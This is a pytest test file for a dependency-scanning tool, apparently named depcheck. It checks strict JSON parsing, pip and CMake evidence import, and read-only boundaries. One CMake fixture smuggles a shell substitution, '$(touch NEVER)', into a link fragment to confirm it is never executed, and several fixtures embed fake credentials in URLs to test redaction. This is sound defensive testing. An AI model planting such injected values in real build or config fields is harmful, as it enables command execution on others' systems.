"""CLI and MCP contracts, dependency services, and external evidence operations."""

import asyncio
import json
import subprocess
import sys
from contextlib import closing
from pathlib import Path
from tempfile import TemporaryDirectory
from types import SimpleNamespace

import pytest
from conftest import JsonResponse
from hypothesis import given, settings
from hypothesis import strategies as st

from depcheck.agent import DependencyAgentService, mcp_server
from depcheck.agent.mcp_server import create_server
from depcheck.cli.command import main
from depcheck.core.engine import RepositoryScanner, RepositoryScanOptions
from depcheck.security.advisories import match_affected_version
from depcheck.security.offline import reevaluate_vulnerabilities
from depcheck.security.osv_client import OSVClient


def make_python_project(root: Path) -> None:
    (root / "requirements.txt").write_text(
        "requests==2.31.0\n",
        encoding="utf-8",
    )
    (root / "app.py").write_text("import requests\n", encoding="utf-8")


@pytest.mark.parametrize("selected", [False, True])
def test_pipenv_category_occurrences_survive_incremental_index_and_readonly_queries(
    tmp_path, selected
):
    (tmp_path / "Pipfile").write_text('[packages]\nrequests="*"\n')
    entry = {
        "version": "==2.31.0",
        "markers": "sys_platform == 'win32'",
        "extras": ["socks"],
    }
    (tmp_path / "Pipfile.lock").write_text(
        json.dumps(
            {
                "default": {"requests": entry},
                "develop": {"requests": entry},
                "deploy": {"requests": entry},
            }
        )
    )
    service = DependencyAgentService(tmp_path)
    selection = {"project_ids": ["pypi:python:."]} if selected else {}
    service.index_repository(**selection)
    cache = tmp_path / ".depcheck/index.sqlite3"
    before = cache.read_bytes(), cache.stat().st_mtime_ns
    explanation = service.explain_dependency("requests", project_id="pypi:python:.")
    rows = explanation["resolutions"]
    assert len(rows) == 3 and len({row["instance"] for row in rows}) == 3
    assert {row["metadata"]["pipenv_category"] for row in rows} == {
        "default",
        "develop",
        "deploy",
    }
    assert {row["metadata"]["source_pointer"] for row in rows} == {
        "/default/requests",
        "/develop/requests",
        "/deploy/requests",
    }
    assert all(
        row["metadata"]["activation"] == "unknown"
        and row["metadata"]["context"]["package"]["extras"] == ["socks"]
        for row in rows
    )
    assert not explanation["evidence_complete"]
    assert (cache.read_bytes(), cache.stat().st_mtime_ns) == before
    refreshed = service.index_repository(**selection)
    if not selected:
        assert refreshed["parsed_manifest_files"] == 0
    assert (
        service.explain_dependency("requests", project_id="pypi:python:.")[
            "resolutions"
        ]
        == rows
    )


def test_strict_json_documents_and_streams_reject_unrepresentable_data():
    from depcheck.ecosystems.static import StaticReadError, parse_json
    from depcheck.evidence.input import evidence_json_decoder, parse_evidence_json

    for raw, message in (
        (b'{"metrics":[1e400]}', "finite"),
        (b'{"metrics":[-1e400]}', "finite"),
        (b'{"extension":[{"value":"\\ud800"}]}', "Unicode"),
        (b'{"extension":{"\\udc00":"value"}}', "Unicode"),
        (b'{"id":"first","id":"last"}', "unique"),
    ):
        with pytest.raises(ValueError, match=message):
            parse_evidence_json(raw)
        with pytest.raises(ValueError, match=message):
            evidence_json_decoder().raw_decode(raw.decode("utf-8"))
        if message == "unique":
            assert parse_json(raw.decode("utf-8"), Path("package.json"))["id"] == "last"
        else:
            with pytest.raises(StaticReadError, match=message):
                parse_json(raw.decode("utf-8"), Path("package.json"))


def test_strict_json_preserves_unicode_and_supported_byte_encodings():
    from depcheck.evidence.input import evidence_json_decoder, parse_evidence_json

    document = '{"name":"\\ud83d\\ude00","extension":{"\\u00e9":[1.25,1e308]}}'
    expected = {"name": "😀", "extension": {"é": [1.25, 1e308]}}
    for encoding in ("utf-8-sig", "utf-16", "utf-32"):
        value = parse_evidence_json(document.encode(encoding))
        assert value == expected
        json.dumps(value, ensure_ascii=False, allow_nan=False).encode("utf-8")
    stream = document + " " + document
    decoder = evidence_json_decoder()
    first, end = decoder.raw_decode(stream)
    second, final = decoder.raw_decode(stream, end + 1)
    assert first == second == expected and final == len(stream)


def test_strict_json_static_syntax_errors_keep_source_positions():
    from depcheck.ecosystems.static import StaticReadError, parse_json

    path = Path("package.json")
    with pytest.raises(StaticReadError) as error:
        parse_json('{\n"dependencies":\n}', path)
    assert error.value.source is not None
    assert error.value.source.path == path
    assert (error.value.source.line, error.value.source.column) == (3, 1)


@pytest.mark.parametrize(
    "kind, raw",
    [
        (
            "scorecard",
            b'{"repo":{"name":"x"},"scorecard":{"version":"1"},"checks":[],"score":1e400}',
        ),
        (
            "runtime",
            b'{"schema":"depcheck.runtime-trace.v1","tool":{"name":"scanner","version":"1","extension":{"\\ud800":"x"}},"records":[]}',
        ),
    ],
)
def test_strict_json_cli_rejects_invalid_assertions_without_output(
    tmp_path, capsys, kind, raw
):
    path = tmp_path / "report.json"
    path.write_bytes(raw)
    before = (path.read_bytes(), path.stat().st_mtime_ns)
    assert main(["evidence", str(tmp_path), kind, "report.json"]) == 2
    captured = capsys.readouterr()
    assert captured.out == ""
    assert "Invalid evidence JSON" in captured.err
    assert (path.read_bytes(), path.stat().st_mtime_ns) == before
    assert not (tmp_path / ".depcheck").exists()


def test_strict_json_govulncheck_rejects_invalid_extension_data(tmp_path):
    path = tmp_path / "govuln.json"
    config = b'{"config":{"protocol_version":"v1.0.0"}}\n'
    for record in (
        b'{"osv":{"id":"GO-2026-0001","extension":1e400}}',
        b'{"osv":{"id":"GO-2026-0001","extension":["\\udfff"]}}',
    ):
        path.write_bytes(config + record)
        before = (path.read_bytes(), path.stat().st_mtime_ns)
        with pytest.raises(ValueError, match="Invalid govulncheck JSON stream"):
            DependencyAgentService(tmp_path).inspect_evidence(
                "govuln.json", "govulncheck"
            )
        assert (path.read_bytes(), path.stat().st_mtime_ns) == before
    assert not (tmp_path / ".depcheck").exists()


@pytest.fixture
def pip_inspect_report():
    # Native pip inspect v1 shape; independently authored boundary records.
    return {
        "version": "1",
        "pip_version": "25.3",
        "environment": {"sys_platform": "win32", "python_version": "3.11"},
        "installed": [
            {
                "metadata": {
                    "name": "Example.Plugin",
                    "version": "1.0rc1",
                    "requires_dist": ["requests; python_version<'3.12'"],
                    "description": "intentionally omitted",
                },
                "metadata_location": "/unavailable/site-packages/example.dist-info",
                "requested": False,
                "installer": "unknown-installer",
            },
            {
                "metadata": {"name": "Example.Plugin", "version": "1.0rc1"},
                "metadata_location": "/unavailable/legacy.egg",
                "direct_url": {
                    "url": "file:///unavailable/editable",
                    "dir_info": {"editable": True},
                },
            },
            {
                "metadata": {"name": "legacy-version", "version": "invalid version"},
                "metadata_location": "/unavailable/legacy.egg-info",
                "installer": "pip",
                "direct_url": {
                    "url": "https://user:credential@example.test/code?token=secret",
                    "vcs_info": {"vcs": "git", "commit_id": "abcdef"},
                },
            },
        ],
    }


def test_pip_inspect_keeps_instances_assertions_and_cli_paging(
    tmp_path, pip_inspect_report, monkeypatch, capsys
):
    import depcheck.evidence.input as evidence_input

    path = tmp_path / "inspect.json"
    path.write_text(json.dumps(pip_inspect_report))
    before = (path.read_bytes(), path.stat().st_mtime_ns)
    reads = []
    original = evidence_input.read_bytes

    def tracked(candidate, **kwargs):
        assert kwargs["project_root"] == tmp_path
        reads.append(candidate)
        return original(candidate, **kwargs)

    monkeypatch.setattr(evidence_input, "read_bytes", tracked)
    service = DependencyAgentService(tmp_path)
    first = service.inspect_evidence("inspect.json", "pip-inspect", limit=1)
    second = service.inspect_evidence("inspect.json", "pip-inspect", limit=1, offset=1)
    final = service.inspect_evidence("inspect.json", "pip-inspect", limit=1, offset=2)
    rows = [page["tables"]["distributions"][0] for page in (first, second, final)]
    assert first["counts"] == {"distributions": 3} and first["next_offset"] == 1
    assert final["next_offset"] is None
    assert rows[0]["name"] == rows[1]["name"] == "example-plugin"
    assert len({row["instance_id"] for row in rows}) == 3
    assert rows[0]["requested"] is False and "requested" not in rows[1]
    assert rows[0]["omitted_metadata_fields"] == ["description"]
    assert rows[1]["direct_url"]["dir_info"]["editable"] is True
    assert rows[2]["version_status"] == "invalid-pep440"
    assert all(
        row["public_identity_status"] == "unverified" and "purl" not in row
        for row in rows
    )
    assert first["metadata"]["environment"]["sys_platform"] == "win32"
    assert first["metadata"]["current_project_installation"] == "not-established"
    assert all(page["finding_effect"] == "none" for page in (first, second, final))
    assert "credential" not in json.dumps(final) and "secret" not in json.dumps(final)
    assert reads == [path, path, path]
    assert before == (path.read_bytes(), path.stat().st_mtime_ns)
    assert not (tmp_path / ".depcheck").exists()
    assert (
        main(
            [
                "evidence",
                str(tmp_path),
                "pip-inspect",
                "inspect.json",
                "--limit",
                "1",
                "--offset",
                "1",
            ]
        )
        == 0
    )
    assert (
        json.loads(capsys.readouterr().out)["tables"]["distributions"][0][
            "source_pointer"
        ]
        == "/installed/1"
    )


@pytest.mark.parametrize(
    "invalid",
    ["version", "requested", "environment", "direct-url", "nested-url", "name"],
)
def test_pip_inspect_rejects_unsupported_or_malformed_native_shapes(
    tmp_path, pip_inspect_report, invalid
):
    report = pip_inspect_report
    if invalid == "version":
        report["version"] = "2"
    elif invalid == "requested":
        report["installed"][0]["requested"] = 0
    elif invalid == "environment":
        report["environment"]["sys_platform"] = ["linux"]
    elif invalid == "direct-url":
        report["installed"][1]["direct_url"] = "file:///unavailable"
    elif invalid == "nested-url":
        report["installed"][1]["direct_url"]["dir_info"]["nested"] = {
            "another": {"too": {"deep": "x"}}
        }
    else:
        report["installed"][0]["metadata"]["name"] = (
            "https://user:credential@example.test/name"
        )
    (tmp_path / "inspect.json").write_text(json.dumps(report))
    with pytest.raises(ValueError) as error:
        DependencyAgentService(tmp_path).inspect_evidence("inspect.json", "pip-inspect")
    assert "credential" not in str(error.value)


@pytest.fixture
def pip_install_report(pip_inspect_report):
    report = pip_inspect_report
    records = report.pop("installed")
    for index, record in enumerate(records):
        record.pop("metadata_location")
        record.pop("installer", None)
        record["is_direct"] = "direct_url" in record
        record["requested"] = index == 0
        record["download_info"] = record.pop(
            "direct_url",
            {"url": "https://files.pythonhosted.org/example.whl", "archive_info": {}},
        )
    records[0]["requested_extras"] = ["security", "socks"]
    records[2]["is_yanked"] = True
    report["install"] = records
    return report


def test_pip_install_report_preserves_plan_instances_without_installation_claims(
    tmp_path, pip_install_report, capsys
):
    path = tmp_path / "report.json"
    path.write_text(json.dumps(pip_install_report))
    before = path.read_bytes(), path.stat().st_mtime_ns
    service = DependencyAgentService(tmp_path)
    pages = [
        service.inspect_evidence("report.json", "pip-install-report", limit=1, offset=i)
        for i in range(3)
    ]
    rows = [page["tables"]["distributions"][0] for page in pages]
    assert pages[0]["counts"] == {"distributions": 3}
    assert pages[0]["next_offset"] == 1 and pages[-1]["next_offset"] is None
    assert len({r["instance_id"] for r in rows}) == 3
    assert rows[0]["name"] == rows[1]["name"] == "example-plugin"
    assert [r["source_pointer"] for r in rows] == [
        "/install/0",
        "/install/1",
        "/install/2",
    ]
    assert rows[0]["requested_extras"] == ["security", "socks"]
    assert rows[0]["is_direct"] is False and rows[1]["is_direct"] is True
    assert "is_yanked" not in rows[0] and rows[2]["is_yanked"] is True
    assert rows[1]["download_info"]["dir_info"]["editable"] is True
    assert rows[2]["version_status"] == "invalid-pep440"
    assert all(
        r["public_identity_status"] == "unverified"
        and "purl" not in r
        and "metadata_location" not in r
        for r in rows
    )
    assert all(
        r["installation_status"] == "not-established; report-may-be-dry-run"
        for r in rows
    )
    assert all(page["finding_effect"] == "none" for page in pages)
    assert pages[0]["metadata"]["current_project_installation"] == "not-established"
    assert pages[0]["metadata"]["report_execution"].startswith("unknown")
    assert pages[0]["metadata"]["environment"]["sys_platform"] == "win32"
    assert "credential" not in json.dumps(pages) and "secret" not in json.dumps(pages)
    assert (
        main(
            [
                "evidence",
                str(tmp_path),
                "pip-install-report",
                "report.json",
                "--offset",
                "1",
                "--limit",
                "1",
            ]
        )
        == 0
    )
    cli = json.loads(capsys.readouterr().out)
    assert cli["tables"]["distributions"] == [rows[1]]
    assert cli["source"]["authority"] == "external-assertion"
    assert (path.read_bytes(), path.stat().st_mtime_ns) == before
    assert not (tmp_path / ".depcheck").exists()


@pytest.mark.parametrize(
    "invalid",
    [
        "version",
        "array",
        "requested",
        "direct",
        "yanked",
        "extras",
        "extras-unrequested",
        "download",
        "nested",
        "duplicate-json",
    ],
)
def test_pip_install_report_rejects_invalid_shapes_without_mutation(
    tmp_path, pip_install_report, invalid
):
    report = pip_install_report
    first = report["install"][0]
    if invalid == "version":
        report["version"] = "2"
    elif invalid == "array":
        report["install"] = {}
    elif invalid == "requested":
        first.pop("requested")
    elif invalid == "direct":
        first["is_direct"] = 0
    elif invalid == "yanked":
        first["is_yanked"] = "false"
    elif invalid == "extras":
        first["requested_extras"] = [False]
    elif invalid == "extras-unrequested":
        first["requested"] = False
    elif invalid == "download":
        first.pop("download_info")
    elif invalid == "nested":
        first["download_info"]["archive_info"] = {
            "hashes": {"sha256": {"bad": "nested"}}
        }
    path = tmp_path / "report.json"
    value = json.dumps(report)
    if invalid == "duplicate-json":
        value = value.replace('"version": "1",', '"version": "1", "version": "2",', 1)
    path.write_text(value)
    before = path.read_bytes(), path.stat().st_mtime_ns
    with pytest.raises(ValueError):
        DependencyAgentService(tmp_path).inspect_evidence(
            "report.json", "pip-install-report"
        )
    assert (path.read_bytes(), path.stat().st_mtime_ns) == before
    assert not (tmp_path / ".depcheck").exists()


@pytest.mark.parametrize("kind", ["pip-inspect", "pip-install-report"])
@pytest.mark.parametrize(
    "location", ["environment", "metadata", "source", "source-info", "hashes"]
)
def test_pip_install_report_and_inspect_reject_credential_bearing_field_keys(
    tmp_path, pip_inspect_report, pip_install_report, kind, location
):
    # Both fixtures derive from the same object; use the selected native shape.
    report = pip_install_report
    if kind == "pip-inspect":
        report["installed"] = report.pop("install")
        for record in report["installed"]:
            record["metadata_location"] = "/not-opened/demo.dist-info"
            record["direct_url"] = record.pop("download_info")
    records = report["install" if kind == "pip-install-report" else "installed"]
    source = records[0][
        "download_info" if kind == "pip-install-report" else "direct_url"
    ]
    targets = {
        "environment": report["environment"],
        "metadata": records[0]["metadata"],
        "source": source,
        "source-info": source["archive_info"],
        "hashes": source["archive_info"].setdefault("hashes", {}),
    }
    canary = "pip-report-key-canary"
    targets[location]["https://user:" + canary + "@example.invalid"] = "opaque"
    path = tmp_path / "report.json"
    path.write_text(json.dumps(report))
    before = path.read_bytes(), path.stat().st_mtime_ns
    with pytest.raises(ValueError, match="field name") as error:
        DependencyAgentService(tmp_path).inspect_evidence("report.json", kind)
    assert canary not in str(error.value)
    assert (path.read_bytes(), path.stat().st_mtime_ns) == before
    assert not (tmp_path / ".depcheck").exists()


def test_reflection_decorators_and_reexports_keep_callable_uncertainty(tmp_path):
    (tmp_path / "lib.py").write_text("def target():\n    pass\n")
    (tmp_path / "exports.py").write_text("from lib import target as public\n")
    (tmp_path / "app.py").write_text(
        "import exports\nfrom exports import public\n"
        "def route(fn):\n    return fn\n"
        "@route\ndef main():\n    public()\n"
        "def reflective():\n    getattr(exports, 'public')()\n"
    )
    spec = {
        "schema": "depcheck.python-call-analysis.v1",
        "sources": [
            {"path": name + ".py", "module": name} for name in ("lib", "exports", "app")
        ],
        "entries": ["app:main", "app:reflective"],
        "vulnerability_symbols": [{"advisory_id": "EXAMPLE", "node_id": "lib:target"}],
    }
    (tmp_path / "analysis.json").write_text(json.dumps(spec))
    result = DependencyAgentService(tmp_path).analyze_python_calls(
        "analysis.json", limit=100
    )
    assert any(
        edge["source"] == "app:main" and edge["target"] == "lib:target"
        for edge in result["tables"]["edges"]
    )
    assert any(
        row["code"] == "calls.decorators" for row in result["tables"]["diagnostics"]
    )
    assert any(
        row["scope"] == "app:reflective" for row in result["tables"]["unresolved_calls"]
    )
    assert result["metadata"]["coverage"]["state"] == "incomplete"
    assert not result["tables"]["assessments"][0]["not_affected_established"]


def mcp_stdio_arguments(*arguments: str) -> list[str]:
    return [
        "-c",
        "import faulthandler, runpy; "
        "faulthandler.dump_traceback_later(10); "
        "runpy.run_module('depcheck.agent.mcp_server', run_name='__main__')",
        *arguments,
    ]


def _make_cmake_reply(root, *, minor=9):
    reply = root / "build/.cmake/api/v1/reply"
    reply.mkdir(parents=True)
    version = {"major": 2, "minor": minor}
    targets = [
        {"id": name + "::@scope", "name": name, "jsonFile": name + ".json"}
        for name in ("app", "library", "codegen")
    ]
    model = {
        "kind": "codemodel",
        "version": version,
        "paths": {"source": "/recorded/source", "build": "/recorded/build"},
        "configurations": [
            {"name": "Debug", "targets": targets},
            {"name": "Release", "targets": [targets[1]]},
        ],
    }
    index = {
        "objects": [{"kind": "codemodel", "version": version, "jsonFile": "model.json"}]
    }
    library, codegen = targets[1]["id"], targets[2]["id"]
    app = {
        "id": targets[0]["id"],
        "name": "app",
        "type": "EXECUTABLE",
        "paths": {"source": ".", "build": "."},
        "dependencies": [{"id": library}, {"id": codegen}],
        "sources": [
            {"path": "src/main.cpp", "compileGroupIndex": 0, "backtrace": 1},
            {
                "path": "/foreign/generated.cpp",
                "isGenerated": True,
                "backtrace": 2,
            },
            {"path": "src/header.hpp"},
        ],
        "link": {
            "commandFragments": [
                {"role": "flags", "fragment": "-Wl,--as-needed"},
                {"role": "libraries", "fragment": "/foreign/lib.a;$(touch NEVER)"},
            ]
        },
    }
    if minor >= 9:
        app.update(
            linkLibraries=[
                {"id": library},
                {"id": library},
                {"fragment": "-lm", "backtrace": 2},
            ],
            compileDependencies=[{"id": library}],
            orderDependencies=[{"id": codegen}],
        )
    bodies = {"index-demo.json": index, "model.json": model, "app.json": app}
    for entry in targets[1:]:
        bodies[entry["jsonFile"]] = {
            "id": entry["id"],
            "name": entry["name"],
            "type": "STATIC_LIBRARY" if entry["name"] == "library" else "UTILITY",
            "paths": {"source": ".", "build": "."},
        }
    if minor >= 9:
        for name, value in bodies.items():
            if name not in {"index-demo.json", "model.json"}:
                value["codemodelVersion"] = version
    for name, value in bodies.items():
        (reply / name).write_text(json.dumps(value), encoding="utf-8")
    return (reply / "index-demo.json").relative_to(root).as_posix(), reply


def test_cmake_model_contract_preserves_relationships_paging_and_read_only_boundaries(
    tmp_path, monkeypatch, capsys
):
    import depcheck.evidence.cmake as cmake_model

    index, reply = _make_cmake_reply(tmp_path)
    cache = tmp_path / ".depcheck/index.sqlite3"
    cache.parent.mkdir()
    cache.write_bytes(b"unrelated derived cache")
    original = {
        path: (path.read_bytes(), path.stat().st_mtime_ns)
        for path in tmp_path.rglob("*")
        if path.is_file()
    }
    actual_read = cmake_model.read_bytes

    def read_only_replies(path, **kwargs):
        assert path.parent == reply
        return actual_read(path, **kwargs)

    monkeypatch.setattr(cmake_model, "read_bytes", read_only_replies)
    service = DependencyAgentService(tmp_path)
    with pytest.raises(ValueError, match="configuration"):
        service.inspect_cmake_model(index)
    rows = {
        key: []
        for key in (
            "targets",
            "relationships",
            "sources",
            "command_fragments",
            "input_files",
        )
    }
    offset = 0
    while True:
        result = service.inspect_cmake_model(
            index, configuration="Debug", limit=2, offset=offset
        )
        assert result["import_complete"] and not result["evidence_complete"]
        assert result["coverage"]["source_freshness"] == "unknown"
        assert result["coverage"]["security"] == "skipped"
        assert result["coverage"]["package_mapping"] == "unsupported"
        for key in rows:
            rows[key].extend(result[key])
        if result["next_offset"] is None:
            break
        offset = result["next_offset"]
    assert [t["name"] for t in rows["targets"]] == ["app", "library", "codegen"]
    assert [r["id"] for r in rows["relationships"] if r["kind"] == "dependencies"] == [
        "library::@scope",
        "codegen::@scope",
    ]
    assert [
        r.get("id", r.get("fragment"))
        for r in rows["relationships"]
        if r["kind"] == "linkLibraries"
    ] == ["library::@scope", "library::@scope", "-lm"]
    assert rows["sources"][1]["reported_path"] == "/foreign/generated.cpp"
    assert rows["sources"][1]["generated"] is True
    assert rows["sources"][0]["location"]["json_pointer"] == "/sources/0"
    assert rows["command_fragments"][1]["fragment"] == "/foreign/lib.a;$(touch NEVER)"
    assert len(rows["input_files"]) == 5
    assert all(len(row["sha256"]) == 64 for row in rows["input_files"])
    assert not (tmp_path / "NEVER").exists()
    assert all(
        (path.read_bytes(), path.stat().st_mtime_ns) == state
        for path, state in original.items()
    )
    assert (
        main(
            [
                "cmake-model",
                str(tmp_path),
                index,
                "--configuration",
                "Debug",
                "--target",
                "app::@scope",
                "--limit",
                "1",
            ]
        )
        == 0
    )
    cli = json.loads(capsys.readouterr().out)
    assert (
        cli["schema"] == "depcheck.cmake-model.v1" and cli["reported_target_count"] == 1
    )


def test_cmake_model_selection_legacy_graph_and_unreadable_neighbors(tmp_path):
    index, reply = _make_cmake_reply(tmp_path, minor=0)
    service = DependencyAgentService(tmp_path)
    legacy = service.inspect_cmake_model(index, configuration="Debug")
    assert {r["kind"] for r in legacy["relationships"]} == {"dependencies"}
    assert legacy["import_complete"] and not legacy["evidence_complete"]
    (reply / "app.json").write_text('{"id":"first","id":"replaced"}')
    release = service.inspect_cmake_model(index, configuration="Release")
    assert release["import_complete"] and [t["name"] for t in release["targets"]] == [
        "library"
    ]
    debug = service.inspect_cmake_model(index, configuration="Debug")
    assert not debug["import_complete"]
    assert [t["detail_status"] for t in debug["targets"]] == [
        "unavailable",
        "reported",
        "reported",
    ]
    assert debug["diagnostics"][0]["code"] == "cmake-model.target-unavailable"
    with pytest.raises(ValueError, match="target"):
        service.inspect_cmake_model(index, configuration="Debug", target="app")


def test_cmake_model_abstract_targets_keep_link_identity_and_versioned_source_context(
    tmp_path,
):
    index, reply = _make_cmake_reply(tmp_path, minor=11)
    model = json.loads((reply / "model.json").read_text())
    imported = {
        "id": "Vendor::Library::@local",
        "name": "Vendor::Library",
        "jsonFile": "vendor.json",
    }
    model["configurations"][0]["abstractTargets"] = [imported]
    (reply / "model.json").write_text(json.dumps(model))
    detail = {
        **{k: imported[k] for k in ("id", "name")},
        "type": "INTERFACE_LIBRARY",
        "paths": {"source": "/foreign", "build": "/foreign"},
        "codemodelVersion": model["version"],
        "imported": True,
        "local": True,
        "abstract": True,
        "symbolic": True,
        "interfaceSources": [{"path": "/foreign/header.hpp", "fileSetIndexes": [0, 1]}],
    }
    (reply / "vendor.json").write_text(json.dumps(detail))
    app = json.loads((reply / "app.json").read_text())
    app["linkLibraries"].append({"id": imported["id"]})
    app["sources"][0]["backtraces"] = [1, 2]
    app["isGeneratorProvided"] = True
    (reply / "app.json").write_text(json.dumps(app))
    service = DependencyAgentService(tmp_path)
    result = service.inspect_cmake_model(index, configuration="Debug", limit=100)
    assert result["import_complete"] and result["reported_target_count"] == 4
    vendor = result["targets"][-1]
    assert (
        vendor["imported"]
        and vendor["local"]
        and vendor["abstract"]
        and vendor["symbolic"]
    )
    assert vendor["collection"] == "abstractTargets"
    assert vendor["location"]["json_pointer"] == "/configurations/0/abstractTargets/0"
    assert result["targets"][0]["isGeneratorProvided"]
    assert result["sources"][0]["backtraces"] == [1, 2]
    assert result["sources"][-1]["collection"] == "interfaceSources"
    assert result["sources"][-1]["fileSetIndexes"] == [0, 1]
    linked = next(r for r in result["relationships"] if r.get("id") == imported["id"])
    assert linked["target_present"] and linked["target_detail_status"] == "reported"
    selected = service.inspect_cmake_model(
        index, configuration="Debug", target="app::@scope", limit=100
    )
    linked = next(r for r in selected["relationships"] if r.get("id") == imported["id"])
    assert linked["target_present"] and linked["target_detail_status"] == "not-selected"
    assert selected["import_complete"]
    exact = service.inspect_cmake_model(
        index, configuration="Debug", target=imported["id"]
    )
    assert exact["targets"][0]["imported"] and exact["reported_target_count"] == 1


@pytest.mark.parametrize(
    "provenance",
    ["duplicate-id", "version-mismatch", "missing-version", "future-field"],
)
def test_cmake_model_inconsistent_target_provenance_is_not_complete(
    tmp_path, provenance
):
    index, reply = _make_cmake_reply(tmp_path)
    if provenance == "duplicate-id":
        model = json.loads((reply / "model.json").read_text())
        model["configurations"][0]["abstractTargets"] = [
            model["configurations"][0]["targets"][0]
        ]
        (reply / "model.json").write_text(json.dumps(model))
        with pytest.raises(ValueError, match="unique"):
            DependencyAgentService(tmp_path).inspect_cmake_model(
                index, configuration="Debug"
            )
        return
    app = json.loads((reply / "app.json").read_text())
    if provenance == "version-mismatch":
        app["codemodelVersion"] = {"major": 2, "minor": 8}
    elif provenance == "missing-version":
        del app["codemodelVersion"]
    else:
        app["interfaceSources"] = [{"path": "header.hpp"}]
    (reply / "app.json").write_text(json.dumps(app))
    result = DependencyAgentService(tmp_path).inspect_cmake_model(
        index, configuration="Debug"
    )
    assert not result["import_complete"] and result["diagnostics"]
    assert result["targets"][1]["detail_status"] == "reported"
    if provenance == "version-mismatch":
        assert result["targets"][0]["detail_status"] == "unavailable"


@pytest.mark.parametrize(
    "boundary",
    [
        "reference",
        "outside-index",
        "symlink",
        "identity",
        "files",
        "bytes",
        "records",
        "unresolved",
        "from-dependency",
    ],
)
def test_cmake_model_input_boundaries_are_rejected_or_qualified(
    tmp_path, monkeypatch, boundary
):
    import depcheck.evidence.cmake as cmake_model

    root = tmp_path / "repo"
    root.mkdir()
    index, reply = _make_cmake_reply(root)
    service = DependencyAgentService(root)
    if boundary == "reference":
        model = json.loads((reply / "model.json").read_text())
        model["configurations"][0]["targets"][0]["jsonFile"] = "../../outside.json"
        (reply / "model.json").write_text(json.dumps(model))
        with pytest.raises(ValueError, match="plain JSON"):
            service.inspect_cmake_model(index, configuration="Debug")
        return
    if boundary == "outside-index":
        (tmp_path / "index-outside.json").write_text("{}")
        from depcheck.filesystem import ProjectPathError

        with pytest.raises(ProjectPathError):
            service.inspect_cmake_model("../index-outside.json", configuration="Debug")
        return
    if boundary == "symlink":
        outside = tmp_path / "external.json"
        outside.write_text((reply / "app.json").read_text())
        (reply / "app.json").unlink()
        try:
            (reply / "app.json").symlink_to(outside)
        except OSError:
            pytest.skip("symlinks unavailable")
    elif boundary == "identity":
        detail = json.loads((reply / "app.json").read_text())
        detail["id"] = "wrong-target"
        (reply / "app.json").write_text(json.dumps(detail))
    elif boundary == "files":
        monkeypatch.setattr(cmake_model, "_MAX_FILES", 3)
    elif boundary == "bytes":
        consumed = sum(
            (reply / name).stat().st_size
            for name in ("index-demo.json", "model.json", "app.json")
        )
        monkeypatch.setattr(cmake_model, "_MAX_BYTES", consumed)
    elif boundary == "records":
        monkeypatch.setattr(cmake_model, "_MAX_RECORDS", 2)
    elif boundary == "unresolved":
        detail = json.loads((reply / "app.json").read_text())
        detail["dependencies"].append({"id": "absent"})
        (reply / "app.json").write_text(json.dumps(detail))
    elif boundary == "from-dependency":
        detail = json.loads((reply / "app.json").read_text())
        detail["linkLibraries"][0]["fromDependency"] = {"id": "absent"}
        (reply / "app.json").write_text(json.dumps(detail))
    result = service.inspect_cmake_model(index, configuration="Debug", limit=100)
    assert not result["import_complete"] and not result["evidence_complete"]
    assert result["diagnostics"]
    if boundary in {"symlink", "identity"}:
        assert [t["detail_status"] for t in result["targets"]] == [
            "unavailable",
            "reported",
            "reported",
        ]
    if boundary == "records":
        assert result["omitted_target_count"] == 2
    if boundary == "unresolved":
        assert any(
            r.get("id") == "absent" and r["target_present"] is False
            for r in result["relationships"]
        )
    if boundary == "from-dependency":
        assert result["relationships"][2]["target_present"] is True
        assert result["relationships"][2]["from_dependency_present"] is False


@pytest.mark.parametrize("kind", ["tool", "mapping"])
def test_split_python_components_require_migrating_legacy_config_scope(tmp_path, kind):
    from depcheck.core.config import ConfigurationError
    from depcheck.indexing import RepositoryIndex, RepositoryIndexer

    for name in ("a", "b"):
        component = tmp_path / name
        component.mkdir()
        (component / "pyproject.toml").write_text(
            f'[project]\nname="{name}"\nversion="1"\ndependencies=["ruff==0.11.0"]\n'
        )
        if kind == "mapping":
            (component / "main.py").write_text("import company_lint\n")

    def configuration(project_id):
        if kind == "mapping":
            return f'[mappings.PyPI."{project_id}"]\ncompany_lint="ruff"\n'
        return (
            f'[[tool-usage]]\necosystem="PyPI"\nproject-id="{project_id}"\n'
            'package="ruff"\nscope="test"\nreason="CI lint"\n'
        )

    config = tmp_path / ".depcheck.toml"
    config.write_text(configuration("pypi:python:."))
    with pytest.raises(ConfigurationError, match="pypi:python:a"):
        RepositoryScanner().scan(tmp_path, RepositoryScanOptions(security=False))
    config.write_text(configuration("pypi:python:a") + configuration("pypi:python:b"))
    RepositoryIndexer().refresh(tmp_path)
    assert not RepositoryIndex(tmp_path).context()["stale"]
    assert (
        not RepositoryScanner()
        .scan(tmp_path, RepositoryScanOptions(security=False))
        .findings
    )
    cache = tmp_path / ".depcheck/index.sqlite3"
    original = cache.read_bytes()
    config.write_text(configuration("pypi:python:."))
    assert RepositoryIndex(tmp_path).context()["stale"]
    with pytest.raises(ConfigurationError, match="pypi:python:b"):
        RepositoryIndexer().refresh(tmp_path)
    assert cache.read_bytes() == original


@pytest.mark.parametrize("reference", ["library", "", 42, [], {}, None])
def test_sbom_rejects_invalid_application_reference_at_cli_boundary(
    tmp_path, capsys, reference
):
    bom = {
        "bomFormat": "CycloneDX",
        "specVersion": "1.7",
        "metadata": {"component": {"bom-ref": reference, "name": "app"}},
        "components": [
            {
                "bom-ref": "library",
                "name": "requests",
                "purl": "pkg:pypi/requests@2.32.4",
            }
        ],
        "dependencies": [{"ref": "library", "dependsOn": ["library"]}],
    }
    path = tmp_path / "bom.json"
    original = json.dumps(bom).encode()
    path.write_bytes(original)
    assert main(["sbom", str(tmp_path), "bom.json"]) == 2
    output = capsys.readouterr()
    assert not output.out and "reference" in output.err
    assert path.read_bytes() == original
    assert not (tmp_path / ".depcheck").exists()


def test_snapshot_comparison_keeps_versions_and_skipped_security_distinct(tmp_path):

    (tmp_path / "main.js").write_text('import "tool";\n')
    for name, version, constraint in (
        ("before.json", "1.0.0", "^1.0.0"),
        ("after.json", "2.0.0", "^2.0.0"),
    ):
        (tmp_path / "package.json").write_text(
            json.dumps({"dependencies": {"tool": constraint}})
        )
        (tmp_path / "package-lock.json").write_text(
            json.dumps({"packages": {"node_modules/tool": {"version": version}}})
        )
        result = RepositoryScanner().scan(
            tmp_path, RepositoryScanOptions(security=False, compatibility=False)
        )
        (tmp_path / name).write_text(json.dumps(result.to_dict()))
